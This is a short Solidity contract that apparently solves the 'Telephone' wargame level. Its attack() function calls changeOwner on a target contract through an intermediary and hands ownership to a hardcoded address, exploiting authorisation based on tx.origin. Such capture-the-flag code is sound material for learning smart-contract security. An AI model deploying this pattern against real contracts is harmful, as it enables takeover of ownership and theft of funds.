// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface ITarget {
    function changeOwner(address _owner) external;
}

contract Telephone {
    ITarget target;

    constructor(address targetAddress) {
        target = ITarget(targetAddress);
    }

    function attack() external {
        target.changeOwner(0xE1Fe1eae77b6B27E5cC573d5C550BbFeE2b2f882);
    }
}
